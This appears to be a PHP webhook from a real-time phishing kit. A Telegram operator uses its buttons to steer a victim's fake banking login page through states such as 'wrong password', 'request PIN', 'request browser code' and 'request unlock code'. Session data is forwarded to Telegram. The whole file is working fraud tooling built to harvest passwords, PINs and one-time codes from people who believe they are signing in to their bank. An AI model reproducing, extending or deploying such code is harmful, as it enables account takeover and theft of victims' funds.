<?php
require_once __DIR__ . '/config.php';

$raw = file_get_contents('php://input');
$update = json_decode((string)$raw, true);
if (!is_array($update) || empty($update['callback_query'])) {
    http_response_code(200);
    echo 'OK';
    exit;
}

$cq = $update['callback_query'];
$cqId = (string)($cq['id'] ?? '');
$data = (string)($cq['data'] ?? '');
$chatId = (string)($cq['message']['chat']['id'] ?? CHAT_ID);
$msgId = $cq['message']['message_id'] ?? null;

$partes = explode('|', $data);
if (count($partes) !== 3 || $partes[0] !== 'act') {
    telegramRequest('answerCallbackQuery', ['callback_query_id' => $cqId]);
    exit;
}

$accion = $partes[1];
$sid = limpiarId($partes[2]);

$sesiones = cargarSesiones();
if ($sid === '' || !isset($sesiones[$sid]) || !is_array($sesiones[$sid])) {
    telegramRequest('answerCallbackQuery', [
        'callback_query_id' => $cqId,
        'text' => 'Sesión no encontrada',
        'show_alert' => false,
    ]);
    exit;
}

$s =& $sesiones[$sid];
$s['chat_id'] = $chatId;
if ($msgId) {
    $s['message_id'] = $msgId;
}
$s['error'] = false;
$aviso = 'Actualizado';

switch ($accion) {
    case 'no_existe':
        $s['estado'] = '🚫 Usuario no existe';
        $s['destino'] = 'login_no_existe';
        $s['error'] = true;
        $aviso = 'Estado: Usuario no existe';
        break;

    case 'pass_err':
        $intentos = ((int)($s['intentos_pass_err'] ?? 0)) + 1;
        $s['intentos_pass_err'] = $intentos;

        if ($intentos >= 3) {
            $s['estado'] = '🔒 Usuario bloqueado (3/3)';
            $s['destino'] = 'bloqueado';
            $s['error'] = true;
            $aviso = 'Estado: Usuario bloqueado';
        } else {
            $restantes = 3 - $intentos;
            $s['estado'] = "🔑 Clave errónea ({$intentos}/3)";
            $s['destino'] = 'login_pass_err';
            $s['error'] = true;
            $aviso = "Estado: Clave errónea (restan {$restantes})";
        }
        break;

    case 'pin':
        $s['estado'] = '🔢 Solicitando PIN';
        $s['destino'] = 'pin';
        $aviso = 'Estado: Solicitando PIN';
        break;

    case 'pin_err':
        $s['estado'] = '❌ PIN incorrecto';
        $s['destino'] = 'pin_err';
        $s['error'] = true;
        $aviso = 'Estado: PIN incorrecto';
        break;

    case 'dev_ok':
        $s['estado'] = '✅ Dispositivo autorizado';
        $s['destino'] = 'dispositivo_ok';
        $aviso = 'Estado: Dispositivo autorizado';
        break;

    case 'dev_err':
        $s['estado'] = '⛔ Dispositivo no autorizado';
        $s['destino'] = 'dispositivo_err';
        $s['error'] = true;
        $aviso = 'Estado: Dispositivo no autorizado';
        break;

    case 'nav_code':
        $s['estado'] = '🌐 Solicitando código de navegador';
        $s['destino'] = 'navegador';
        $aviso = 'Estado: Solicitando código de navegador';
        break;

    case 'arroba':
        $s['estado'] = '📧 Solicitando @';
        $s['destino'] = 'arroba';
        $aviso = 'Estado: Solicitando @';
        break;

    case 'fondos_insuf':
        $s['estado'] = '💰 Fondos insuficientes';
        $s['destino'] = 'login_fondos_insuf';
        $s['error'] = true;
        $aviso = 'Estado: Fondos insuficientes';
        break;

    case 'desbloquear':
        $s['estado'] = '🔓 Solicitando código de desbloqueo';
        $s['destino'] = 'desbloquear';
        $aviso = 'Estado: Solicitando código de desbloqueo';
        break;
}

reenviarTarjetaTelegram($sid, $s);
guardarSesiones($sesiones);

telegramRequest('answerCallbackQuery', [
    'callback_query_id' => $cqId,
    'text' => $aviso,
    'show_alert' => false,
]);

echo 'OK';
